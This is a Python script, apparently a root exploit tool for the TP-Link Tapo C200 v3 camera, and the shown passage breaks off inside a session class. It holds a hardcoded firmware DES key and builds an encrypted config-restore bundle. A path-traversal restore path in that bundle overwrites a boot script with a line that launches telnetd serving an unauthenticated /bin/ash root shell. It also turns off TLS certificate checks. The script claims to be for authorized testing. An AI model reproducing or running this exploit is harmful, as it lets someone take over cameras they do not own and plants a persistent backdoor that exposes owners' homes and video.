#!/usr/bin/env python3
"""Build and upload a Tapo C200 v3 config-restore root test payload.

This is intended for local, authorized testing on a camera you own or have
explicit permission to administer. It uses authenticated Tapo login, then posts
the C200 v3 firmware's encrypted restore bundle to /admin/system/upload_conf.
"""

from __future__ import annotations

import argparse
import base64
import getpass
import hashlib
import http.client
import json
import os
import re
import secrets
import socket
import ssl
import subprocess
import sys
import time
from pathlib import Path


C200_CONF_KEY = b"jklsd*%&"
FILE_START = "@FILE_START@"
FILE_PATH = "@FILE_PATH@"
FILE_END = "@FILE_END@"
TELNET_IAC = 255
TELNET_DONT = 254
TELNET_DO = 253
TELNET_WONT = 252
TELNET_WILL = 251
TELNET_SB = 250
TELNET_SE = 240
LOADSENSOR_RESTORE_PATH = "/etc/config/../../data/cfg/loadSensor"
LOADSENSOR_MARK_BEGIN = "C200_ROOT_STAGE_BEGIN"
LOADSENSOR_MARK_END = "C200_ROOT_STAGE_END"
C200_STOCK_LOADSENSOR_SOURCE = "builtin-c200-v3-1.3.7-loadSensor"
C200_STOCK_LOADSENSOR = b"""#!/bin/sh

echo "======================INSMOD jz drivers====================="
cd /lib/modules/3.10.14/

echo "======================INSMOD audio.ko====================="
insmod audio.ko spk_gpio=-1

echo "======================INSMOD tx-isp-t31.ko====================="
insmod tx-isp-t31.ko isp_clk=125000000

echo "======================INSMOD sensor_sc2336_t31.ko====================="
insmod sensor_sc2336_t31.ko reset_gpio=16

echo "======================INSMOD avpu.ko====================="
insmod avpu.ko

#echo "======================INSMOD audio.ko====================="
#insmod audio.ko spk_gpio=-1

echo "======================INSMOD done====================="
"""


SBOX = [
    0x63, 0x7C, 0x77, 0x7B, 0xF2, 0x6B, 0x6F, 0xC5, 0x30, 0x01, 0x67, 0x2B, 0xFE, 0xD7, 0xAB, 0x76,
    0xCA, 0x82, 0xC9, 0x7D, 0xFA, 0x59, 0x47, 0xF0, 0xAD, 0xD4, 0xA2, 0xAF, 0x9C, 0xA4, 0x72, 0xC0,
    0xB7, 0xFD, 0x93, 0x26, 0x36, 0x3F, 0xF7, 0xCC, 0x34, 0xA5, 0xE5, 0xF1, 0x71, 0xD8, 0x31, 0x15,
    0x04, 0xC7, 0x23, 0xC3, 0x18, 0x96, 0x05, 0x9A, 0x07, 0x12, 0x80, 0xE2, 0xEB, 0x27, 0xB2, 0x75,
    0x09, 0x83, 0x2C, 0x1A, 0x1B, 0x6E, 0x5A, 0xA0, 0x52, 0x3B, 0xD6, 0xB3, 0x29, 0xE3, 0x2F, 0x84,
    0x53, 0xD1, 0x00, 0xED, 0x20, 0xFC, 0xB1, 0x5B, 0x6A, 0xCB, 0xBE, 0x39, 0x4A, 0x4C, 0x58, 0xCF,
    0xD0, 0xEF, 0xAA, 0xFB, 0x43, 0x4D, 0x33, 0x85, 0x45, 0xF9, 0x02, 0x7F, 0x50, 0x3C, 0x9F, 0xA8,
    0x51, 0xA3, 0x40, 0x8F, 0x92, 0x9D, 0x38, 0xF5, 0xBC, 0xB6, 0xDA, 0x21, 0x10, 0xFF, 0xF3, 0xD2,
    0xCD, 0x0C, 0x13, 0xEC, 0x5F, 0x97, 0x44, 0x17, 0xC4, 0xA7, 0x7E, 0x3D, 0x64, 0x5D, 0x19, 0x73,
    0x60, 0x81, 0x4F, 0xDC, 0x22, 0x2A, 0x90, 0x88, 0x46, 0xEE, 0xB8, 0x14, 0xDE, 0x5E, 0x0B, 0xDB,
    0xE0, 0x32, 0x3A, 0x0A, 0x49, 0x06, 0x24, 0x5C, 0xC2, 0xD3, 0xAC, 0x62, 0x91, 0x95, 0xE4, 0x79,
    0xE7, 0xC8, 0x37, 0x6D, 0x8D, 0xD5, 0x4E, 0xA9, 0x6C, 0x56, 0xF4, 0xEA, 0x65, 0x7A, 0xAE, 0x08,
    0xBA, 0x78, 0x25, 0x2E, 0x1C, 0xA6, 0xB4, 0xC6, 0xE8, 0xDD, 0x74, 0x1F, 0x4B, 0xBD, 0x8B, 0x8A,
    0x70, 0x3E, 0xB5, 0x66, 0x48, 0x03, 0xF6, 0x0E, 0x61, 0x35, 0x57, 0xB9, 0x86, 0xC1, 0x1D, 0x9E,
    0xE1, 0xF8, 0x98, 0x11, 0x69, 0xD9, 0x8E, 0x94, 0x9B, 0x1E, 0x87, 0xE9, 0xCE, 0x55, 0x28, 0xDF,
    0x8C, 0xA1, 0x89, 0x0D, 0xBF, 0xE6, 0x42, 0x68, 0x41, 0x99, 0x2D, 0x0F, 0xB0, 0x54, 0xBB, 0x16,
]
INV_SBOX = [0] * 256
for _i, _v in enumerate(SBOX):
    INV_SBOX[_v] = _i
RCON = [0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36]


DES_IP = [
    58, 50, 42, 34, 26, 18, 10, 2, 60, 52, 44, 36, 28, 20, 12, 4,
    62, 54, 46, 38, 30, 22, 14, 6, 64, 56, 48, 40, 32, 24, 16, 8,
    57, 49, 41, 33, 25, 17, 9, 1, 59, 51, 43, 35, 27, 19, 11, 3,
    61, 53, 45, 37, 29, 21, 13, 5, 63, 55, 47, 39, 31, 23, 15, 7,
]
DES_FP = [
    40, 8, 48, 16, 56, 24, 64, 32, 39, 7, 47, 15, 55, 23, 63, 31,
    38, 6, 46, 14, 54, 22, 62, 30, 37, 5, 45, 13, 53, 21, 61, 29,
    36, 4, 44, 12, 52, 20, 60, 28, 35, 3, 43, 11, 51, 19, 59, 27,
    34, 2, 42, 10, 50, 18, 58, 26, 33, 1, 41, 9, 49, 17, 57, 25,
]
DES_E = [
    32, 1, 2, 3, 4, 5, 4, 5, 6, 7, 8, 9,
    8, 9, 10, 11, 12, 13, 12, 13, 14, 15, 16, 17,
    16, 17, 18, 19, 20, 21, 20, 21, 22, 23, 24, 25,
    24, 25, 26, 27, 28, 29, 28, 29, 30, 31, 32, 1,
]
DES_P = [
    16, 7, 20, 21, 29, 12, 28, 17, 1, 15, 23, 26, 5, 18, 31, 10,
    2, 8, 24, 14, 32, 27, 3, 9, 19, 13, 30, 6, 22, 11, 4, 25,
]
DES_PC1 = [
    57, 49, 41, 33, 25, 17, 9, 1, 58, 50, 42, 34, 26, 18,
    10, 2, 59, 51, 43, 35, 27, 19, 11, 3, 60, 52, 44, 36,
    63, 55, 47, 39, 31, 23, 15, 7, 62, 54, 46, 38, 30, 22,
    14, 6, 61, 53, 45, 37, 29, 21, 13, 5, 28, 20, 12, 4,
]
DES_PC2 = [
    14, 17, 11, 24, 1, 5, 3, 28, 15, 6, 21, 10,
    23, 19, 12, 4, 26, 8, 16, 7, 27, 20, 13, 2,
    41, 52, 31, 37, 47, 55, 30, 40, 51, 45, 33, 48,
    44, 49, 39, 56, 34, 53, 46, 42, 50, 36, 29, 32,
]
# The firmware DES routine uses zero-based bit-array tables. This PC2
# table intentionally mirrors the uhttpd table, including its duplicated 46.
FIRMWARE_DES_PC2 = [
    13, 16, 10, 23, 0, 4, 2, 27,
    14, 5, 20, 9, 22, 18, 11, 3,
    25, 7, 15, 6, 26, 19, 12, 1,
    40, 51, 30, 36, 46, 54, 29, 39,
    50, 44, 32, 46, 43, 48, 38, 55,
    33, 52, 45, 41, 49, 35, 28, 31,
]
DES_SHIFTS = [1, 1, 2, 2, 2, 2, 2, 2, 1, 2, 2, 2, 2, 2, 2, 1]
DES_SBOXES = [
    [
        [14, 4, 13, 1, 2, 15, 11, 8, 3, 10, 6, 12, 5, 9, 0, 7],
        [0, 15, 7, 4, 14, 2, 13, 1, 10, 6, 12, 11, 9, 5, 3, 8],
        [4, 1, 14, 8, 13, 6, 2, 11, 15, 12, 9, 7, 3, 10, 5, 0],
        [15, 12, 8, 2, 4, 9, 1, 7, 5, 11, 3, 14, 10, 0, 6, 13],
    ],
    [
        [15, 1, 8, 14, 6, 11, 3, 4, 9, 7, 2, 13, 12, 0, 5, 10],
        [3, 13, 4, 7, 15, 2, 8, 14, 12, 0, 1, 10, 6, 9, 11, 5],
        [0, 14, 7, 11, 10, 4, 13, 1, 5, 8, 12, 6, 9, 3, 2, 15],
        [13, 8, 10, 1, 3, 15, 4, 2, 11, 6, 7, 12, 0, 5, 14, 9],
    ],
    [
        [10, 0, 9, 14, 6, 3, 15, 5, 1, 13, 12, 7, 11, 4, 2, 8],
        [13, 7, 0, 9, 3, 4, 6, 10, 2, 8, 5, 14, 12, 11, 15, 1],
        [13, 6, 4, 9, 8, 15, 3, 0, 11, 1, 2, 12, 5, 10, 14, 7],
        [1, 10, 13, 0, 6, 9, 8, 7, 4, 15, 14, 3, 11, 5, 2, 12],
    ],
    [
        [7, 13, 14, 3, 0, 6, 9, 10, 1, 2, 8, 5, 11, 12, 4, 15],
        [13, 8, 11, 5, 6, 15, 0, 3, 4, 7, 2, 12, 1, 10, 14, 9],
        [10, 6, 9, 0, 12, 11, 7, 13, 15, 1, 3, 14, 5, 2, 8, 4],
        [3, 15, 0, 6, 10, 1, 13, 8, 9, 4, 5, 11, 12, 7, 2, 14],
    ],
    [
        [2, 12, 4, 1, 7, 10, 11, 6, 8, 5, 3, 15, 13, 0, 14, 9],
        [14, 11, 2, 12, 4, 7, 13, 1, 5, 0, 15, 10, 3, 9, 8, 6],
        [4, 2, 1, 11, 10, 13, 7, 8, 15, 9, 12, 5, 6, 3, 0, 14],
        [11, 8, 12, 7, 1, 14, 2, 13, 6, 15, 0, 9, 10, 4, 5, 3],
    ],
    [
        [12, 1, 10, 15, 9, 2, 6, 8, 0, 13, 3, 4, 14, 7, 5, 11],
        [10, 15, 4, 2, 7, 12, 9, 5, 6, 1, 13, 14, 0, 11, 3, 8],
        [9, 14, 15, 5, 2, 8, 12, 3, 7, 0, 4, 10, 1, 13, 11, 6],
        [4, 3, 2, 12, 9, 5, 15, 10, 11, 14, 1, 7, 6, 0, 8, 13],
    ],
    [
        [4, 11, 2, 14, 15, 0, 8, 13, 3, 12, 9, 7, 5, 10, 6, 1],
        [13, 0, 11, 7, 4, 9, 1, 10, 14, 3, 5, 12, 2, 15, 8, 6],
        [1, 4, 11, 13, 12, 3, 7, 14, 10, 15, 6, 8, 0, 5, 9, 2],
        [6, 11, 13, 8, 1, 4, 10, 7, 9, 5, 0, 15, 14, 2, 3, 12],
    ],
    [
        [13, 2, 8, 4, 6, 15, 11, 1, 10, 9, 3, 14, 5, 0, 12, 7],
        [1, 15, 13, 8, 10, 3, 7, 4, 12, 5, 6, 11, 0, 14, 9, 2],
        [7, 11, 4, 1, 9, 12, 14, 2, 0, 6, 10, 13, 15, 3, 5, 8],
        [2, 1, 14, 7, 4, 10, 8, 13, 15, 12, 9, 0, 3, 5, 6, 11],
    ],
]


def sha256_hex(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8")).hexdigest().upper()


def md5_hex(data: bytes) -> str:
    return hashlib.md5(data).hexdigest()


def is_private_target(host: str) -> bool:
    lower = host.lower()
    if lower.startswith("[") and "]" in lower:
        lower = lower[1:lower.index("]")]
    elif ":" in lower:
        lower = lower.rsplit(":", 1)[0]
    if lower == "localhost" or lower.endswith(".local"):
        return True
    if re.match(r"^127\.", lower):
        return True
    if re.match(r"^10\.", lower):
        return True
    if re.match(r"^192\.168\.", lower):
        return True
    match = re.match(r"^172\.(\d+)\.", lower)
    return bool(match and 16 <= int(match.group(1)) <= 31)


def gmul(a: int, b: int) -> int:
    result = 0
    for _ in range(8):
        if b & 1:
            result ^= a
        carry = a & 0x80
        a = (a << 1) & 0xFF
        if carry:
            a ^= 0x1B
        b >>= 1
    return result


def key_expansion(key: bytes) -> list[list[int]]:
    if len(key) != 16:
        raise ValueError("AES-128 key must be 16 bytes")
    words = [list(key[i:i + 4]) for i in range(0, 16, 4)]
    for i in range(4, 44):
        temp = words[i - 1].copy()
        if i % 4 == 0:
            temp = temp[1:] + temp[:1]
            temp = [SBOX[b] for b in temp]
            temp[0] ^= RCON[i // 4]
        words.append([a ^ b for a, b in zip(words[i - 4], temp)])
    return [sum(words[i:i + 4], []) for i in range(0, 44, 4)]


def add_round_key(state: list[int], round_key: list[int]) -> None:
    for i in range(16):
        state[i] ^= round_key[i]


def sub_bytes(state: list[int]) -> None:
    for i in range(16):
        state[i] = SBOX[state[i]]


def inv_sub_bytes(state: list[int]) -> None:
    for i in range(16):
        state[i] = INV_SBOX[state[i]]


def shift_rows(state: list[int]) -> None:
    rows = [[state[r + 4 * c] for c in range(4)] for r in range(4)]
    for r in range(1, 4):
        rows[r] = rows[r][r:] + rows[r][:r]
    for r in range(4):
        for c in range(4):
            state[r + 4 * c] = rows[r][c]


def inv_shift_rows(state: list[int]) -> None:
    rows = [[state[r + 4 * c] for c in range(4)] for r in range(4)]
    for r in range(1, 4):
        rows[r] = rows[r][-r:] + rows[r][:-r]
    for r in range(4):
        for c in range(4):
            state[r + 4 * c] = rows[r][c]


def mix_columns(state: list[int]) -> None:
    for c in range(4):
        i = 4 * c
        a0, a1, a2, a3 = state[i:i + 4]
        state[i + 0] = gmul(a0, 2) ^ gmul(a1, 3) ^ a2 ^ a3
        state[i + 1] = a0 ^ gmul(a1, 2) ^ gmul(a2, 3) ^ a3
        state[i + 2] = a0 ^ a1 ^ gmul(a2, 2) ^ gmul(a3, 3)
        state[i + 3] = gmul(a0, 3) ^ a1 ^ a2 ^ gmul(a3, 2)


def inv_mix_columns(state: list[int]) -> None:
    for c in range(4):
        i = 4 * c
        a0, a1, a2, a3 = state[i:i + 4]
        state[i + 0] = gmul(a0, 14) ^ gmul(a1, 11) ^ gmul(a2, 13) ^ gmul(a3, 9)
        state[i + 1] = gmul(a0, 9) ^ gmul(a1, 14) ^ gmul(a2, 11) ^ gmul(a3, 13)
        state[i + 2] = gmul(a0, 13) ^ gmul(a1, 9) ^ gmul(a2, 14) ^ gmul(a3, 11)
        state[i + 3] = gmul(a0, 11) ^ gmul(a1, 13) ^ gmul(a2, 9) ^ gmul(a3, 14)


def aes_encrypt_block(block: bytes, round_keys: list[list[int]]) -> bytes:
    state = list(block)
    add_round_key(state, round_keys[0])
    for round_index in range(1, 10):
        sub_bytes(state)
        shift_rows(state)
        mix_columns(state)
        add_round_key(state, round_keys[round_index])
    sub_bytes(state)
    shift_rows(state)
    add_round_key(state, round_keys[10])
    return bytes(state)


def aes_decrypt_block(block: bytes, round_keys: list[list[int]]) -> bytes:
    state = list(block)
    add_round_key(state, round_keys[10])
    for round_index in range(9, 0, -1):
        inv_shift_rows(state)
        inv_sub_bytes(state)
        add_round_key(state, round_keys[round_index])
        inv_mix_columns(state)
    inv_shift_rows(state)
    inv_sub_bytes(state)
    add_round_key(state, round_keys[0])
    return bytes(state)


def pkcs7_pad(data: bytes) -> bytes:
    pad = 16 - (len(data) % 16)
    return data + bytes([pad]) * pad


def pkcs7_unpad(data: bytes) -> bytes:
    if not data:
        raise ValueError("empty AES plaintext")
    pad = data[-1]
    if pad < 1 or pad > 16 or data[-pad:] != bytes([pad]) * pad:
        raise ValueError("invalid PKCS#7 padding")
    return data[:-pad]


def aes_cbc_encrypt(data: bytes, key: bytes, iv: bytes) -> bytes:
    round_keys = key_expansion(key)
    prev = iv
    out = bytearray()
    padded = pkcs7_pad(data)
    for offset in range(0, len(padded), 16):
        block = padded[offset:offset + 16]
        enc = aes_encrypt_block(bytes(a ^ b for a, b in zip(block, prev)), round_keys)
        out.extend(enc)
        prev = enc
    return bytes(out)


def aes_cbc_decrypt(data: bytes, key: bytes, iv: bytes) -> bytes:
    if len(data) % 16:
        raise ValueError("AES-CBC ciphertext length must be a multiple of 16")
    round_keys = key_expansion(key)
    prev = iv
    out = bytearray()
    for offset in range(0, len(data), 16):
        block = data[offset:offset + 16]
        dec = aes_decrypt_block(block, round_keys)
        out.extend(a ^ b for a, b in zip(dec, prev))
        prev = block
    return pkcs7_unpad(bytes(out))


def aes_encrypt_base64(plain_text: str, key: bytes, iv: bytes) -> str:
    return base64.b64encode(aes_cbc_encrypt(plain_text.encode("utf-8"), key, iv)).decode("ascii")


def aes_decrypt_base64(cipher_text: str, key: bytes, iv: bytes) -> str:
    return aes_cbc_decrypt(base64.b64decode(cipher_text), key, iv).decode("utf-8")


def permute(value: int, table: list[int], input_bits: int) -> int:
    out = 0
    for position in table:
        out = (out << 1) | ((value >> (input_bits - position)) & 1)
    return out


def rotate_left(value: int, shift: int, bits: int) -> int:
    mask = (1 << bits) - 1
    return ((value << shift) & mask) | (value >> (bits - shift))


def des_subkeys(key: bytes) -> list[int]:
    if len(key) != 8:
        raise ValueError("DES key must be 8 bytes")
    key56 = permute(int.from_bytes(key, "big"), DES_PC1, 64)
    c = (key56 >> 28) & 0x0FFFFFFF
    d = key56 & 0x0FFFFFFF
    keys = []
    for shift in DES_SHIFTS:
        c = rotate_left(c, shift, 28)
        d = rotate_left(d, shift, 28)
        keys.append(permute((c << 28) | d, DES_PC2, 56))
    return keys


def des_f(r: int, subkey: int) -> int:
    expanded = permute(r, DES_E, 32) ^ subkey
    sbox_out = 0
    for index in range(8):
        chunk = (expanded >> (42 - 6 * index)) & 0x3F
        row = ((chunk & 0x20) >> 4) | (chunk & 0x01)
        col = (chunk >> 1) & 0x0F
        sbox_out = (sbox_out << 4) | DES_SBOXES[index][row][col]
    return permute(sbox_out, DES_P, 32)


def des_block(block: bytes, key: bytes, decrypt: bool = False) -> bytes:
    if len(block) != 8:
        raise ValueError("DES block must be 8 bytes")
    keys = des_subkeys(key)
    if decrypt:
        keys = list(reversed(keys))
    value = permute(int.from_bytes(block, "big"), DES_IP, 64)
    l = (value >> 32) & 0xFFFFFFFF
    r = value & 0xFFFFFFFF
    for subkey in keys:
        l, r = r, l ^ des_f(r, subkey)
    final_value = permute((r << 32) | l, DES_FP, 64)
    return final_value.to_bytes(8, "big")


def des_ecb(data: bytes, key: bytes, decrypt: bool = False) -> bytes:
    if len(data) % 8:
        raise ValueError("DES-ECB input length must be a multiple of 8")
    return b"".join(firmware_des_block(data[offset:offset + 8], key, decrypt) for offset in range(0, len(data), 8))


def firmware_bits(block: bytes) -> list[int]:
    return [(byte >> bit) & 1 for byte in block for bit in range(8)]


def firmware_bytes(bits: list[int]) -> bytes:
    out = bytearray()
    for offset in range(0, len(bits), 8):
        value = 0
        for bit in range(8):
            value |= (bits[offset + bit] & 1) << bit
        out.append(value)
    return bytes(out)


def firmware_permute(bits: list[int], table: list[int]) -> list[int]:
    return [bits[index] for index in table]


def firmware_des_subkeys(key: bytes) -> list[list[int]]:
    if len(key) != 8:
        raise ValueError("DES key must be 8 bytes")
    state = firmware_permute(firmware_bits(key), [value - 1 for value in DES_PC1])
    subkeys = []
    for shift in DES_SHIFTS:
        state = state[shift:28] + state[:shift] + state[28 + shift:] + state[28:28 + shift]
        subkeys.append(firmware_permute(state, FIRMWARE_DES_PC2))
    return subkeys


def firmware_des_sbox(bits: list[int]) -> list[int]:
    out: list[int] = []
    for index in range(8):
        start = index * 6
        row = (bits[start] << 1) + bits[start + 5]
        col = (bits[start + 1] << 3) + (bits[start + 2] << 2) + (bits[start + 3] << 1) + bits[start + 4]
        value = DES_SBOXES[index][row][col]
        out.extend([(value & 0x08) >> 3, (value & 0x04) >> 2, (value & 0x02) >> 1, value & 0x01])
    return out


def firmware_des_block(block: bytes, key: bytes, decrypt: bool = False) -> bytes:
    if len(block) != 8:
        raise ValueError("DES block must be 8 bytes")
    subkeys = firmware_des_subkeys(key)
    if decrypt:
        subkeys = list(reversed(subkeys))
    bits = firmware_permute(firmware_bits(block), [value - 1 for value in DES_IP])
    for round_index, subkey in enumerate(subkeys):
        right = bits[32:64]
        expanded = firmware_permute(right, [value - 1 for value in DES_E])
        mixed = [(expanded[i] ^ subkey[i]) for i in range(48)]
        f_out = firmware_permute(firmware_des_sbox(mixed), [value - 1 for value in DES_P])
        bits[:32] = [(bits[i] ^ f_out[i]) for i in range(32)]
        if round_index != 15:
            bits = bits[32:64] + bits[:32]
    return firmware_bytes(firmware_permute(bits, [value - 1 for value in DES_FP]))


def firmware_pad(data: bytes) -> bytes:
    rem = len(data) % 8
    if rem == 0:
        return data
    out = bytearray(data + b"\0" * (8 - rem))
    out[-1] = 8 - rem
    return bytes(out)


def firmware_unpad(data: bytes) -> bytes:
    if not data or len(data) % 8:
        raise ValueError("decrypted restore payload is not 8-byte aligned")
    pad = data[-1]
    if not (1 <= pad < 8):
        return data
    content_len = len(data) - pad
    if data[content_len:-1] != b"\0" * (pad - 1):
        return data
    return data[:content_len]


def make_restore_entry(restore_path: str, contents: bytes | str) -> bytes:
    if not restore_path.startswith("/etc/config/"):
        raise ValueError("restore paths must start with /etc/config/")
    body = contents.encode("utf-8") if isinstance(contents, str) else contents
    if not body.endswith(b"\n"):
        body += b"\n"
    return (
        f"{FILE_START}\n{FILE_PATH}={restore_path}\n".encode("utf-8")
        + body
        + f"{FILE_END}\n".encode("utf-8")
    )


def telnet_stage_block(telnet_port: int) -> bytes:
    return f"""# {LOADSENSOR_MARK_BEGIN}
LOG=/tmp/c200_loadSensor_stage.log
echo c200_stage_start >> "$LOG"
/usr/sbin/telnetd -p {telnet_port} -l /bin/ash >>"$LOG" 2>&1 &
echo telnetd_started_port_{telnet_port} >> "$LOG"
# {LOADSENSOR_MARK_END}
""".encode("utf-8")


def merge_loadsensor_script(base: bytes, telnet_port: int) -> bytes:
    if not base.strip():
        raise ValueError("base loadSensor file is empty")
    if b"\0" in base:
        raise ValueError("base loadSensor file looks binary")
    if LOADSENSOR_MARK_BEGIN.encode() in base:
        return base

    block = telnet_stage_block(telnet_port)
    lines = base.splitlines(keepends=True)
    if lines and lines[0].startswith(b"#!"):
        return lines[0] + b"\n" + block + b"\n" + b"".join(lines[1:])
    return b"#!/bin/sh\n\n" + block + b"\n" + base


def append_unique_entry(entries: list[tuple[str, bytes]], target: str, body: bytes) -> None:
    if not any(existing_target == target for existing_target, _ in entries):
        entries.append((target, body))


def build_bundle(
    payload: str,
    telnet_port: int,
    custom_script: Path | None,
    base_loadsensor: bytes | None,
) -> tuple[bytes, list[dict]]:
    entries: list[tuple[str, bytes]] = []
    if payload in {"marker", "both"}:
        append_unique_entry(entries, "/etc/config/../../data/core_dump_debug", b"1\n")
    if payload in {"shell", "both"}:
        if base_loadsensor is None:
            raise ValueError("shell payloads require a base /data/cfg/loadSensor file")
        append_unique_entry(entries, LOADSENSOR_RESTORE_PATH, merge_loadsensor_script(base_loadsensor, telnet_port))
    if payload == "custom-script":
        if custom_script is None:
            raise ValueError("--script-file is required for --payload custom-script")
        append_unique_entry(entries, LOADSENSOR_RESTORE_PATH, custom_script.read_bytes())
    bundle = b"".join(make_restore_entry(target, body) for target, body in entries)
    meta = [{"restorePath": target, "bytes": len(body)} for target, body in entries]
    return bundle, meta


def build_restore_blob(dev_name: str, bundle: bytes) -> tuple[bytes, bytes]:
    if not dev_name or "," in dev_name or "\n" in dev_name:
        raise ValueError("device name must be non-empty and must not contain comma or newline")
    candidate = bytes(bundle)
    while True:
        header = f"{md5_hex(candidate)},{dev_name}\n".encode("utf-8")
        plain = header + candidate
        if len(plain) % 8 != 0:
            break
        candidate += b"\n"
    return des_ecb(firmware_pad(plain), C200_CONF_KEY), candidate


def decrypt_restore_blob(blob: bytes) -> dict:
    if not blob or len(blob) % 8:
        raise ValueError("encrypted restore blob length must be a non-zero multiple of 8")
    plain = firmware_unpad(des_ecb(blob, C200_CONF_KEY, decrypt=True))
    newline = plain.find(b"\n")
    if newline < 0:
        raise ValueError("restore blob has no header newline")
    header = plain[:newline].decode("utf-8", "replace")
    if "," not in header:
        raise ValueError("restore header has no md5/device-name comma")
    stored_md5, dev_name = header.split(",", 1)
    bundle = plain[newline + 1:]
    actual_md5 = md5_hex(bundle)
    return {
        "plain": plain,
        "bundle": bundle,
        "storedMd5": stored_md5,
        "actualMd5": actual_md5,
        "md5Ok": stored_md5 == actual_md5,
        "devName": dev_name,
        "entries": parse_bundle(bundle),
    }


def parse_bundle(bundle: bytes) -> list[dict]:
    text = bundle.decode("utf-8", "replace")
    lines = text.splitlines()
    entries = []
    index = 0
    while index < len(lines):
        if lines[index].strip() != FILE_START:
            index += 1
            continue
        index += 1
        if index >= len(lines) or not lines[index].startswith(f"{FILE_PATH}="):
            entries.append({"error": "missing path", "line": index + 1})
            continue
        restore_path = lines[index][len(FILE_PATH) + 1:]
        index += 1
        content_lines = 0
        while index < len(lines) and lines[index].strip() != FILE_END:
            content_lines += 1
            index += 1
        entries.append({"restorePath": restore_path, "contentLines": content_lines})
        index += 1
    return entries


def ssl_context() -> ssl.SSLContext:
    context = ssl._create_unverified_context()
    try:
        context.minimum_version = ssl.TLSVersion.TLSv1
    except Exception:
        pass
    try:
        context.set_ciphers("DEFAULT:@SECLEVEL=0")
    except Exception:
        pass
    return context


def http_request(host: str, path: str, method: str = "GET", body: bytes | None = None, headers: dict | None = None, timeout: int = 15, scheme: str = "https") -> dict:
    if scheme == "https":
        conn = http.client.HTTPSConnection(host, timeout=timeout, context=ssl_context())
    elif scheme == "http":
        conn = http.client.HTTPConnection(host, timeout=timeout)
    else:
        raise ValueError("scheme must be http or https")
    request_headers = dict(headers or {})
    if body is not None:
        request_headers.setdefault("Content-Length", str(len(body)))
    conn.request(method, path, body=body, headers=request_headers)
    response = conn.getresponse()
    data = response.read()
    result = {"status": response.status, "headers": dict(response.getheaders()), "body": data}
    conn.close()
    return result


def login_legacy_hash(host: str, username: str, pwd_hash: str, scheme: str) -> dict:
    body = json.dumps({
        "method": "login",
        "params": {"encrypt_type": "1", "password": pwd_hash, "username": username},
    }, separators=(",", ":")).encode()
    login = json.loads(http_request(host, "/", "POST", body, {"Content-Type": "application/json"}, scheme=scheme)["body"].decode())
    if login.get("error_code") != 0:
        err = RuntimeError(f"Legacy hash login failed: {login}")
        data = login.get("result", {}).get("data", login.get("data", {}))
        wait = data.get("sec_left", data.get("time"))
        err.wait_seconds = wait if isinstance(wait, (int, float)) else None
        raise err
    result = login.get("result", {})
    stok = result.get("stok")
    if not stok:
        raise RuntimeError(f"Legacy hash login did not return stok: {login}")
    return {"stok": stok, "seq": 0, "key": None, "iv": None, "cnonce": "", "auth": "legacy-hash"}


def login_once(host: str, username: str, pwd_hash: str, scheme: str) -> dict:
    cnonce = secrets.token_hex(8).upper()
    login1_body = json.dumps({"method": "login", "params": {"cnonce": cnonce, "encrypt_type": "3", "username": username}}, separators=(",", ":")).encode()
    login1 = json.loads(http_request(host, "/", "POST", login1_body, {"Content-Type": "application/json"}, scheme=scheme)["body"].decode())
    server_nonce = login1.get("result", {}).get("data", {}).get("nonce")
    if not server_nonce:
        encrypt_types = login1.get("result", {}).get("data", {}).get("encrypt_type", [])
        if isinstance(encrypt_types, list) and any(str(item) in {"1", "2"} for item in encrypt_types):
            return login_legacy_hash(host, username, pwd_hash, scheme)
        err = RuntimeError(f"Handshake failed before nonce: {login1}")
        data = login1.get("result", {}).get("data", login1.get("data", {}))
        wait = data.get("sec_left", data.get("time"))
        err.wait_seconds = wait if isinstance(wait, (int, float)) else None
        raise err

    expected_confirm = sha256_hex(cnonce + pwd_hash + server_nonce) + server_nonce + cnonce
    device_confirm = login1.get("result", {}).get("data", {}).get("device_confirm")
    if device_confirm and device_confirm != expected_confirm:
        raise RuntimeError("Device confirmation failed")

    digest_passwd = sha256_hex(pwd_hash + cnonce + server_nonce) + cnonce + server_nonce
    login2_body = json.dumps({
        "method": "login",
        "params": {"cnonce": cnonce, "encrypt_type": "3", "digest_passwd": digest_passwd, "username": username},
    }, separators=(",", ":")).encode()
    login2 = json.loads(http_request(host, "/", "POST", login2_body, {"Content-Type": "application/json"}, scheme=scheme)["body"].decode())
    if login2.get("error_code") != 0:
        err = RuntimeError(f"Login failed: {login2}")
        wait = login2.get("result", {}).get("data", {}).get("time")
        err.wait_seconds = wait if isinstance(wait, (int, float)) else None
        raise err

    hashed_key = sha256_hex(cnonce + pwd_hash + server_nonce)
    key = bytes.fromhex(sha256_hex("lsk" + cnonce + server_nonce + hashed_key)[:32])
    iv = bytes.fromhex(sha256_hex("ivb" + cnonce + server_nonce + hashed_key)[:32])
    return {"stok": login2["result"]["stok"], "seq": int(login2["result"]["start_seq"]), "key": key, "iv": iv, "cnonce": cnonce, "auth": "nonce"}


def login_with_backoff(host: str, username: str, pwd_hash: str, scheme: str, attempts: int = 8) -> dict:
    for attempt in range(attempts):
        try:
            return login_once(host, username, pwd_hash, scheme)
        except RuntimeError as err:
            wait = getattr(err, "wait_seconds", None)
            if wait is None or attempt == attempts - 1:
                raise
            wait = max(float(wait), 2.0)
            print(f"Login rejected/throttled, waiting {wait + 2:.0f}s...", file=sys.stderr)
            time.sleep(wait + 2)
    raise RuntimeError("unreachable")


def login_resolving_scheme(host: str, username: str, pwd_hash: str, scheme: str) -> tuple[dict, str]:
    if scheme != "auto":
        return login_with_backoff(host, username, pwd_hash, scheme), scheme

    errors: list[str] = []
    for candidate in ("https", "http"):
        try:
            return login_with_backoff(host, username, pwd_hash, candidate), candidate
        except (OSError, ssl.SSLError, http.client.HTTPException, json.JSONDecodeError, UnicodeDecodeError) as err:
            errors.append(f"{candidate}: {type(err).__name__}: {err}")
        except RuntimeError as err:
            # Keep trying so auto mode can fall back from HTTPS to a local
            # QEMU/uhttpd HTTP harness.
            errors.append(f"{candidate}: {err}")
    raise RuntimeError("Login failed with --scheme auto (" + "; ".join(errors) + ")")


class TapoSession:
    def __init__(self, host: str, pwd_hash: str, login: dict, scheme: str = "https"):
        self.host = host
        self.pwd_hash = pwd_hash
        self.scheme = scheme
        self.stok = login["stok"]
        self.seq = login["seq"]
        self.key = login["key"]
        self.iv = login["iv"]
        self.cnonce = login["cnonce"]
        self.auth = login.get("auth", "nonce")

    def direct_path(self, path: str) -> str:
        return path if path.startswith("/stok=") else f"/stok={self.stok}{path}"

